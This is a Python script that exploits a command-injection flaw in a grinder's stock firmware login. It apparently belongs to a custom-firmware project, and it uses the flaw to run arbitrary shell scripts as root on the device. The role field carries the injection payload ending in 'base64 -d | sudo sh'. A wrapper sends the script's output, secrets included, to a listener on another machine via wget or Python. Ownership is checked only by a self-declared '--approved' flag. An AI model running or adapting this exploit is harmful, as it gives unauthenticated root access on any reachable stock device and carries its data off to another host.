#!/usr/bin/env python3
"""Run a shell script as root on a grinder that still runs the stock firmware, and bring its output back.

It goes through the stock web login's flaw (README.md): the script, wrapped in base64, is sent as the
login's role field and the grinder runs it with sudo. The login's reply carries no output, so the
wrapper posts the script's output back to this computer, which the grinder has to be able to reach.

  stock.py --approved --host <address> --command 'id; uname -a'
  stock.py --approved --host <address> < script.sh
  stock.py --show --host <address> --command 'id'    prints what would be sent, and sends nothing

--approved states that you own this grinder and approve running this script on it: the tool refuses
without it. The output comes back as it is, secrets included, so read a file with care. A script is
at most 6,000 bytes, and its output is waited for as long as --timeout (60 s), never longer.

[live] Used on a stock grinder on the vendor's V01.16 build #24, from the stock system's own login.
"""

import argparse
import base64
import http.client
import http.server
import json
import os
import re
import socket
import ssl
import sys
import threading

# What runs on the grinder, as root. The script's output goes to a file and is posted back from there,
# so that it arrives even when the login's own reply never does.
WRAPPER = """out=$(mktemp /tmp/ra.XXXXXX) || exit 1
(
{script}
) > "$out" 2>&1
echo "--- exit $? ---" >> "$out"
url=http://{listener}/
wget -q -T 8 -O /dev/null --post-file="$out" "$url" 2>/dev/null ||
	python3 -c "import sys, urllib.request; urllib.request.urlopen(urllib.request.Request(sys.argv[1], data=open(sys.argv[2], 'rb').read()), timeout=8)" "$url" "$out"
rm -f "$out"
"""
# The role field as the stock login's checkLogin() builds its shell command around it: a quote ends
# the command it meant to run, and what follows is run by the shell.
ROLE = "x'; echo %s | base64 -d | sudo sh; '"
# Well above what a shell command line takes comfortably on the grinder.
MAX_SCRIPT_BYTES = 6000


def local_address(host):
    """This computer's address on the way to the grinder, which is the one the grinder can answer."""
    probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        probe.connect((host, 9))
        return probe.getsockname()[0]
    finally:
        probe.close()


class Collector(http.server.HTTPServer):
    """Takes one POST and keeps its body and sender."""

    def __init__(self, address):
        self.received = threading.Event()
        self.body = None
        self.peer = None
        self.posts = 0
        super().__init__(address, http.server.BaseHTTPRequestHandler)

    def server_bind(self):
        self.socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        super().server_bind()

    def finish_request(self, request, client_address):
        class Handler(http.server.BaseHTTPRequestHandler):
            def do_POST(handler):
                length = int(handler.headers.get("Content-Length") or 0)
                self.body = handler.rfile.read(length)
                self.peer = client_address[0]
                self.posts += 1
                handler.send_response(200)
                handler.end_headers()
                self.received.set()

            def log_message(handler, *args):
                pass

        Handler(request, client_address, self)


def request_body(script, listener):
    """The body of the login request that runs the script: the wrapped script as the role field."""
    wrapped = WRAPPER.format(script=script, listener=listener)
    return json.dumps({"userRole": ROLE % base64.b64encode(wrapped.encode()).decode(), "password": "x"}).encode()


def send(host, port, body, timeout):
    """Post the login request. The grinder answers only once the script has run, so the reply can take as
    long as the script. A reply that never comes is not a failure by itself: the output may still arrive."""
    context = ssl.create_default_context()
    context.check_hostname = False
    context.verify_mode = ssl.CERT_NONE  # the certificate is the grinder's own, signed by nobody
    connection = http.client.HTTPSConnection(host, port, timeout=timeout + 20, context=context)
    try:
        connection.request("POST", "/rest_api/login", body, {"Content-Type": "application/json"})
        response = connection.getresponse()
        response.read()
        if response.status == 200:
            # checkLogin() answers 200 only for a role and password it knows, so the flaw may be mended. A
            # grinder that runs our firmware answers 200 to every path with its page: it is not on the stock system.
            print("[the grinder answered the login with 200: it is not on the stock system, or the flaw is mended; "
                  "nothing ran]", file=sys.stderr)
    except OSError as error:
        print(f"[no reply to the login request: {error}]", file=sys.stderr)
    finally:
        connection.close()


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--host", required=True, help="the grinder's address")
    parser.add_argument("--port", type=int, default=443, help="the stock web interface's HTTPS port")
    parser.add_argument("--approved", action="store_true", help="you own this grinder and approve this script on it")
    parser.add_argument("--command", help="one shell line; otherwise the script is read from standard input")
    parser.add_argument("--timeout", type=int, default=60, help="seconds to wait for the output, at most 300")
    parser.add_argument("--listener", help="ADDRESS:PORT for the grinder to post the output to (default: this "
                        "computer's address on the way to the grinder, any port)")
    parser.add_argument("--show", action="store_true", help="print what would be sent, and send nothing")
    args = parser.parse_args()

    script = args.command if args.command else sys.stdin.read()
    if not script.strip():
        sys.exit("no script given")
    if len(script.encode()) > MAX_SCRIPT_BYTES:
        sys.exit(f"the script is over {MAX_SCRIPT_BYTES} bytes: send a file another way")
    if not 0 < args.timeout <= 300:
        sys.exit("--timeout is 1 to 300 seconds")
    if args.show:
        print(request_body(script, args.listener or "ADDRESS:PORT").decode())
        return None
    if not args.approved:
        sys.exit("the login flaw is used only on a grinder you own and approve it on: pass --approved when you do")

    if args.listener:
        given = args.listener.rsplit(":", 1)
        if len(given) != 2 or not given[1].isdigit():
            sys.exit("--listener is ADDRESS:PORT")
        where = (given[0], int(given[1]))
    else:
        where = (local_address(args.host), 0)
    listener = Collector(where)
    address = "%s:%d" % listener.server_address[:2]
    threading.Thread(target=listener.serve_forever, daemon=True).start()
    try:
        send(args.host, args.port, request_body(script, address), args.timeout)
        if not listener.received.wait(args.timeout):
            sys.exit(f"no output arrived from the grinder within {args.timeout} s; can it reach {address}?")
        text = listener.body.decode("utf-8", "replace")
        # Which address the grinder answered from: it changes when the grinder changes network.
        print(f"[reply from {listener.peer}]", file=sys.stderr)
    finally:
        listener.shutdown()
        listener.server_close()
    print(text, end="")
    return None if text.rstrip().endswith("--- exit 0 ---") else 1


if __name__ == "__main__":
    sys.exit(main())
